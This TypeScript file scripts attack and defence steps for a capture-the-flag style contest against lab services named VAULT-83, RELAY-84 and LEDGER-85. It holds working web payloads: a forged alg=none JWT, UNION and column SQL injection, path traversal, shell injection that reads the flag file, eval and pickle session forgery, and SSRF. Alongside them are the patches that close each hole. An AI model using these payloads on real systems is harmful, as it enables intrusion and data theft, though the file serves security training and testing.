import type { ChallengeId, SectorId, Side, SectorMeta } from "../types.js";
import { resolveChallenge, type ChallengeSpec } from "../challenge/registry.js";
import { extraAttacks, extraDefends, POOL_PATCHES } from "./scripted-pools.js";

export interface Step {
  label: string;
  sector?: SectorId | "ALL";
  run(hooks: FighterHooks): Promise<string>;
}

export interface ScriptedPlanOptions {
  side: Side;
  challenge: ChallengeId;
  allowForkTest: boolean;
  aggressive?: boolean;
}

export interface FighterHooks {
  shell(command: string): Promise<{ stdout: string; stderr: string; exitCode: number }>;
  http(method: string, path: string, body?: string, auth?: string, headers?: Record<string, string>): Promise<{ status: number; body: string }>;
  forkTest(commands: string, sector: SectorId | "ALL", note: string): Promise<{ passed: boolean; summary: string }>;
  submitFlag(flag: string): Promise<{ accepted: boolean; message: string }>;
}

function forgedNoneJwt(): string {
  const header = Buffer.from(JSON.stringify({ alg: "none", typ: "JWT" })).toString("base64url");
  const body = Buffer.from(JSON.stringify({ sub: "analyst", role: "admin" })).toString("base64url");
  return `${header}.${body}.`;
}

/* --------------------------------------------------------------- VAULT-83 */

const vault83Patches = {
  sqlParam: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = 'rows = conn.execute(f"SELECT id, codename, year FROM dossiers WHERE id = {raw_id}").fetchall()'
new = 'rows = conn.execute("SELECT id, codename, year FROM dossiers WHERE id = ?", (int(raw_id),)).fetchall()'
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("vault lookup parameterized")
else:
    print("already patched")
PY
challengectl restart`,

  exportGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = """        target = os.path.join(EXPORT_DIR, name)
        try:
            with open(target, encoding="utf-8", errors="replace") as fh:"""
new = """        target = os.path.realpath(os.path.join(EXPORT_DIR, name))
        root = os.path.realpath(EXPORT_DIR)
        if not target.startswith(root + os.sep):
            return self.reply(403, {"error": "denied"})
        try:
            with open(target, encoding="utf-8", errors="replace") as fh:"""
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("export path confined")
else:
    print("already patched")
PY
challengectl restart`,

  jwtPin: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''    if header.get("alg") == "none":
        try:
            return json.loads(b64u_decode(body_b64))
        except Exception:
            return None
'''
new = '''    if header.get("alg") == "none":
        return None
'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("alg=none refused")
else:
    print("already patched")
PY
challengectl restart`,

  execAllowlist: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '        try:\n            proc = subprocess.run(cmd, shell=True, capture_output=True, timeout=8, text=True, env={**os.environ, "FLAG_PATH": flag_path("B2")})'
new = '''        if cmd not in ("true", "uname -s"):
            return 403, {"error": "command not allowlisted"}
        try:
            proc = subprocess.run(cmd.split(), shell=False, capture_output=True, timeout=8, text=True)'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("exec allowlisted")
else:
    print("already patched")
PY
challengectl restart`,
} as const;

/* --------------------------------------------------------------- RELAY-84 */

const relay84Patches = {
  evalGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''        try:
            rendered = eval(f'f"{template}"', {"read_flag": read_flag, "os": os}, {"unit": unit, "code": code})'''
new = '''        try:
            rendered = template.replace("{unit}", unit).replace("{code}", code)'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("render eval removed")
else:
    print("already patched")
PY
challengectl restart`,

  pickleGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''        try:
            obj = pickle.loads(base64.b64decode(token))
            return obj if isinstance(obj, dict) else None'''
new = '''        try:
            import hashlib as _hashlib, hmac as _hmac, json as _json
            raw_b64, sig = token.split(".", 1)
            raw = base64.b64decode(raw_b64)
            expected = _hmac.new(_SESSION_KEY, raw, _hashlib.sha256).hexdigest()
            if not _hmac.compare_digest(sig, expected):
                return None
            obj = _json.loads(raw.decode("utf-8"))
            return obj if isinstance(obj, dict) else None'''
if old in src:
    src = src.replace("STARTED_AT = time.time()", "STARTED_AT = time.time()\n_SESSION_KEY = os.urandom(32)", 1)
    src = src.replace(old, new)
    old_issue = '''        blob = base64.b64encode(pickle.dumps({"user": user, "clearance": 1})).decode()'''
    new_issue = '''        import hashlib as _hashlib, hmac as _hmac, json as _json
        raw = _json.dumps({"user": user, "clearance": 1}).encode("utf-8")
        sig = _hmac.new(_SESSION_KEY, raw, _hashlib.sha256).hexdigest()
        blob = base64.b64encode(raw).decode() + "." + sig'''
    src = src.replace(old_issue, new_issue)
    open(p, "w").write(src)
    print("session token switched to HMAC-signed JSON")
else:
    print("already patched")
PY
challengectl restart`,

  ssrfGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''        try:
            req = urllib.request.Request(url, headers={"X-Relay-Internal": "1"})'''
new = '''        parsed = urllib.parse.urlparse(url)
        if parsed.scheme not in ("http", "https") or (parsed.hostname or "") not in ("127.0.0.1", "localhost", "relay.local") or parsed.path.startswith("/internal"):
            return self.reply(403, {"error": "url not allowed"})
        try:
            req = urllib.request.Request(url)'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("fetch host allowlisted, internal header dropped")
else:
    print("already patched")
PY
challengectl restart`,

  backupGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '        if not target.startswith(root):'
new = '''        if os.path.commonpath([root, target]) != root or not target.startswith(root + os.sep):'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("backup confined with commonpath")
else:
    print("already patched")
PY
challengectl restart`,
} as const;

/* -------------------------------------------------------------- LEDGER-85 */

const ledger85Patches = {
  roleGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '        record.update(data)'
new = '''        record["role"] = "clerk"
        if "role" in data:
            return self.reply(400, {"error": "role cannot be set"})'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("mass assignment blocked")
else:
    print("already patched")
PY
challengectl restart`,

  idorGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''            row = conn.execute("SELECT id, owner, memo FROM entries WHERE id = ?", (entry_id,)).fetchone()
        finally:
            conn.close()
        if not row:
            return self.reply(404, {"error": "not found"})
        return self.reply(200, {"id": row[0], "owner": row[1], "memo": row[2]})'''
new = '''            row = conn.execute("SELECT id, owner, memo FROM entries WHERE id = ?", (entry_id,)).fetchone()
        finally:
            conn.close()
        if not row:
            return self.reply(404, {"error": "not found"})
        if row[1] != u["username"]:
            return self.reply(403, {"error": "not your entry"})
        return self.reply(200, {"id": row[0], "owner": row[1], "memo": row[2]})'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("ledger ownership enforced")
else:
    print("already patched")
PY
challengectl restart`,

  sigGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''        expected = sign_msg(msg)
        return expected.startswith(sig)'''
new = '''        expected = sign_msg(msg)
        return len(sig) == len(expected) and hmac.compare_digest(expected, sig)'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("signature length + constant time enforced")
else:
    print("already patched")
PY
challengectl restart`,

  reportGuard: String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
old = '''        cols = (query.get("cols") or ["id,memo"])[0]'''
new = '''        cols = (query.get("cols") or ["id,memo"])[0]
        allowed = {"id", "memo", "owner"}
        if not set(c.strip() for c in cols.split(",")).issubset(allowed):
            return self.reply(403, {"error": "column not allowed"})'''
if old in src:
    open(p, "w").write(src.replace(old, new))
    print("report column allowlist installed")
else:
    print("already patched")
PY
challengectl restart`,
} as const;

export const PATCHES = {
  vault83: vault83Patches,
  relay84: relay84Patches,
  ledger85: ledger85Patches,
  ...POOL_PATCHES,
} as const;

/** A change that visibly breaks the service, used to prove fork_test refuses it. */
const recklessBreak = String.raw`python3 - <<'PY'
import os
p = os.environ["SERVICE_FILE"]
src = open(p).read()
marker = "    def _route(self, method: str"
broken = "    def _route(self, method: str\n        return None"
if marker in src and "return None\n    def _route" not in src:
    open(p, "w").write(src.replace(marker, broken, 1))
    print("route handler disabled")
else:
    print("already broken")
PY
challengectl restart`;

function applyWithOptionalFork(
  opts: ScriptedPlanOptions,
  patch: string,
  sector: SectorId,
  note: string,
  doneLabel: string,
): (h: FighterHooks) => Promise<string> {
  return async (h) => {
    if (opts.allowForkTest) {
      const probe = await h.forkTest(patch, sector, note);
      if (!probe.passed) return `fork_test aborted: ${probe.summary}`;
    }
    const res = await h.shell(patch);
    return `${doneLabel}, exit ${res.exitCode}`;
  };
}

function flagFrom(body: string): string | undefined {
  return /FLAG\{[^}]+\}/.exec(body)?.[0];
}

/* ------------------------------------------------------------- attack sets */

function vault83Attacks(): Step[] {
  const lfi: Step = {
    label: "path traversal on /export",
    sector: "A2",
    run: async (h) => {
      const res = await h.http("GET", "/export?f=../../flag");
      const flag = flagFrom(res.body);
      if (!flag) return `lfi answered ${res.status}, route held`;
      const v = await h.submitFlag(flag);
      return `lfi captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const jwt: Step = {
    label: "forged alg=none JWT on /admin/secrets",
    sector: "B1",
    run: async (h) => {
      const res = await h.http("GET", "/admin/secrets", undefined, `Bearer ${forgedNoneJwt()}`);
      const flag = flagFrom(res.body);
      if (!flag) return `jwt answered ${res.status}, route held`;
      const v = await h.submitFlag(flag);
      return `jwt captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const sqli: Step = {
    label: "UNION SQLi on /vault classified table",
    sector: "A1",
    run: async (h) => {
      const q = encodeURIComponent("0 UNION SELECT 99, label, secret FROM classified");
      const res = await h.http("GET", `/vault?id=${q}`);
      const flag = flagFrom(res.body);
      if (!flag) return `sqli answered ${res.status}, table held`;
      const v = await h.submitFlag(flag);
      return `sqli captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const cmdi: Step = {
    label: "shell injection on /exec/run",
    sector: "B2",
    run: async (h) => {
      const res = await h.http("GET", `/exec/run?cmd=${encodeURIComponent("cat $FLAG_PATH")}`);
      const flag = flagFrom(res.body);
      if (!flag) return `cmdi answered ${res.status}, runner held`;
      const v = await h.submitFlag(flag);
      return `cmdi captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  return [lfi, jwt, sqli, cmdi];
}

function relay84Attacks(): Step[] {
  const evalInj: Step = {
    label: "f-string eval injection on /render",
    sector: "A1",
    run: async (h) => {
      const res = await h.http("POST", "/render", JSON.stringify({ template: "{read_flag()}" }));
      const flag = flagFrom(res.body);
      if (!flag) return `render answered ${res.status}, eval blocked`;
      const v = await h.submitFlag(flag);
      return `eval captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const pickleStep: Step = {
    label: "forged pickle session with clearance 5",
    sector: "A2",
    run: async (h) => {
      const forged = "gAJ9cQAoWAQAAAB1c2VycQFYBAAAAHJvb3RxAlgJAAAAY2xlYXJhbmNlcQNLBXUu";
      const res = await h.http("GET", "/session/secret", undefined, `Bearer ${forged}`);
      const flag = flagFrom(res.body);
      if (!flag) return `session secret answered ${res.status}, pickle refused`;
      const v = await h.submitFlag(flag);
      return `pickle captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const ssrf: Step = {
    label: "SSRF into /internal/warhead via /fetch",
    sector: "B1",
    run: async (h) => {
      const health = await h.http("GET", "/health");
      const port = /"port":\s*(\d+)/.exec(health.body)?.[1] ?? "8080";
      const target = encodeURIComponent(`http://127.0.0.1:${port}/internal/warhead`);
      const res = await h.http("GET", `/fetch?url=${target}`);
      const flag = flagFrom(res.body);
      if (!flag) return `fetch answered ${res.status}, ssrf blocked`;
      const v = await h.submitFlag(flag);
      return `ssrf captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const prefix: Step = {
    label: "startswith prefix bypass on /backup",
    sector: "B2",
    run: async (h) => {
      const res = await h.http("GET", "/backup?name=../backup_vault/warhead.txt");
      const flag = flagFrom(res.body);
      if (!flag) return `backup answered ${res.status}, prefix guard held`;
      const v = await h.submitFlag(flag);
      return `prefix bypass captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  return [evalInj, pickleStep, ssrf, prefix];
}

function ledger85Attacks(): Step[] {
  const massAssign: Step = {
    label: "mass assignment to role=commander on /account/register",
    sector: "A1",
    run: async (h) => {
      const user = `cmdr_${Math.random().toString(36).slice(2, 7)}`;
      const reg = await h.http("POST", "/account/register", JSON.stringify({ username: user, password: "pw85", role: "commander" }));
      const token = /"token":\s*"([^"]+)"/.exec(reg.body)?.[1];
      if (!token) return `register answered ${reg.status}, role injection refused`;
      const vault = await h.http("GET", "/account/vault", undefined, `Bearer ${token}`);
      const flag = flagFrom(vault.body);
      if (!flag) return `account vault answered ${vault.status}, role stayed clerk`;
      const v = await h.submitFlag(flag);
      return `mass assignment captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const idor: Step = {
    label: "IDOR on /ledger?entry_id=1",
    sector: "A2",
    run: async (h) => {
      const user = `clerk_${Math.random().toString(36).slice(2, 7)}`;
      const reg = await h.http("POST", "/account/register", JSON.stringify({ username: user, password: "pw85" }));
      const token = /"token":\s*"([^"]+)"/.exec(reg.body)?.[1];
      if (!token) return `register answered ${reg.status}`;
      const res = await h.http("GET", "/ledger?entry_id=1", undefined, `Bearer ${token}`);
      const flag = flagFrom(res.body);
      if (!flag) return `ledger answered ${res.status}, ownership enforced`;
      const v = await h.submitFlag(flag);
      return `idor captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  const sigPrefix: Step = {
    label: "prefix signature bypass on /verify/release",
    sector: "B1",
    run: async (h) => {
      for (const c of "0123456789abcdef") {
        const probe = await h.http("GET", `/verify/release?sig=${c}`);
        const flag = flagFrom(probe.body);
        if (flag) {
          const v = await h.submitFlag(flag);
          return `signature prefix captured with sig=${c} (${v.accepted ? "accepted" : v.message})`;
        }
      }
      return "signature prefix answered 403 across all single hex chars";
    },
  };
  const colInj: Step = {
    label: "SQL column injection on /report",
    sector: "B2",
    run: async (h) => {
      const cols = encodeURIComponent("id,memo,(SELECT secret FROM warhead)");
      const res = await h.http("GET", `/report?cols=${cols}`);
      const flag = flagFrom(res.body);
      if (!flag) return `report answered ${res.status}, columns allowlisted`;
      const v = await h.submitFlag(flag);
      return `column injection captured (${v.accepted ? "accepted" : v.message})`;
    },
  };
  return [massAssign, idor, sigPrefix, colInj];
}

/* ------------------------------------------------------------- defend sets */

function vault83Defends(opts: ScriptedPlanOptions): Step[] {
  return [
    {
      label: "confine /export to the archive directory",
      sector: "A2",
      run: applyWithOptionalFork(opts, vault83Patches.exportGuard, "A2", "confine export path", "export guarded"),
    },
    {
      label: "refuse alg=none JWT tokens",
      sector: "B1",
      run: applyWithOptionalFork(opts, vault83Patches.jwtPin, "B1", "reject unsigned tokens", "jwt pinned"),
    },
    {
      label: "parameterize the /vault dossier lookup",
      sector: "A1",
      run: applyWithOptionalFork(opts, vault83Patches.sqlParam, "A1", "parameterize SQL lookup", "vault parameterized"),
    },
    {
      label: "allowlist commands on /exec/run",
      sector: "B2",
      run: applyWithOptionalFork(opts, vault83Patches.execAllowlist, "B2", "allowlist exec commands", "exec allowlisted"),
    },
  ];
}

function relay84Defends(opts: ScriptedPlanOptions): Step[] {
  return [
    {
      label: "replace eval rendering on /render",
      sector: "A1",
      run: applyWithOptionalFork(opts, relay84Patches.evalGuard, "A1", "remove template eval", "render sanitized"),
    },
    {
      label: "switch session tokens from pickle to JSON",
      sector: "A2",
      run: applyWithOptionalFork(opts, relay84Patches.pickleGuard, "A2", "drop pickle deserialization", "session tokens JSON"),
    },
    {
      label: "allowlist /fetch hosts and drop internal header",
      sector: "B1",
      run: applyWithOptionalFork(opts, relay84Patches.ssrfGuard, "B1", "block SSRF", "fetch host allowlisted"),
    },
    {
      label: "confine /backup with commonpath",
      sector: "B2",
      run: applyWithOptionalFork(opts, relay84Patches.backupGuard, "B2", "close prefix bypass", "backup confined"),
    },
  ];
}

function ledger85Defends(opts: ScriptedPlanOptions): Step[] {
  return [
    {
      label: "block role field on /account/register",
      sector: "A1",
      run: applyWithOptionalFork(opts, ledger85Patches.roleGuard, "A1", "block mass assignment", "role injection blocked"),
    },
    {
      label: "enforce ledger ownership",
      sector: "A2",
      run: applyWithOptionalFork(opts, ledger85Patches.idorGuard, "A2", "add ownership check", "ledger ownership enforced"),
    },
    {
      label: "enforce signature length and constant-time compare",
      sector: "B1",
      run: applyWithOptionalFork(opts, ledger85Patches.sigGuard, "B1", "close prefix signature bug", "signature hardened"),
    },
    {
      label: "allowlist report columns",
      sector: "B2",
      run: applyWithOptionalFork(opts, ledger85Patches.reportGuard, "B2", "block column injection", "report columns allowlisted"),
    },
  ];
}

/* ------------------------------------------------------------------ export */

function forkAblation(opts: ScriptedPlanOptions): Step {
  return {
    label: "shadow-test a handler-disabling edit",
    sector: "ALL",
    run: async (h) => {
      if (!opts.allowForkTest) return "no fork_test here, so the breaking edit is never attempted";
      const probe = await h.forkTest(recklessBreak, "ALL", "disable the request handler");
      return probe.passed
        ? `clone survived unexpectedly: ${probe.summary}`
        : `fork_test blocked the breaking edit: ${probe.summary}`;
    },
  };
}

export function scriptedPlan(opts: ScriptedPlanOptions): Step[] {
  const spec = resolveChallenge(opts.challenge);
  const rival: Side = opts.side === "west" ? "east" : "west";

  const recon: Step = {
    label: `recon ${rival} /health`,
    run: async (h) => {
      const res = await h.http("GET", "/health");
      return `rival /health answered ${res.status}`;
    },
  };

  const attacks =
    spec.id === "relay84" ? relay84Attacks()
      : spec.id === "ledger85" ? ledger85Attacks()
      : spec.id === "vault83" ? vault83Attacks()
      : extraAttacks(spec.id);
  const defends =
    spec.id === "relay84" ? relay84Defends(opts)
      : spec.id === "ledger85" ? ledger85Defends(opts)
      : spec.id === "vault83" ? vault83Defends(opts)
      : extraDefends(spec.id, opts);

  const plan = opts.aggressive ? [recon, ...attacks, ...defends] : [...defends, recon, ...attacks];
  plan.push(forkAblation(opts));
  return plan;
}
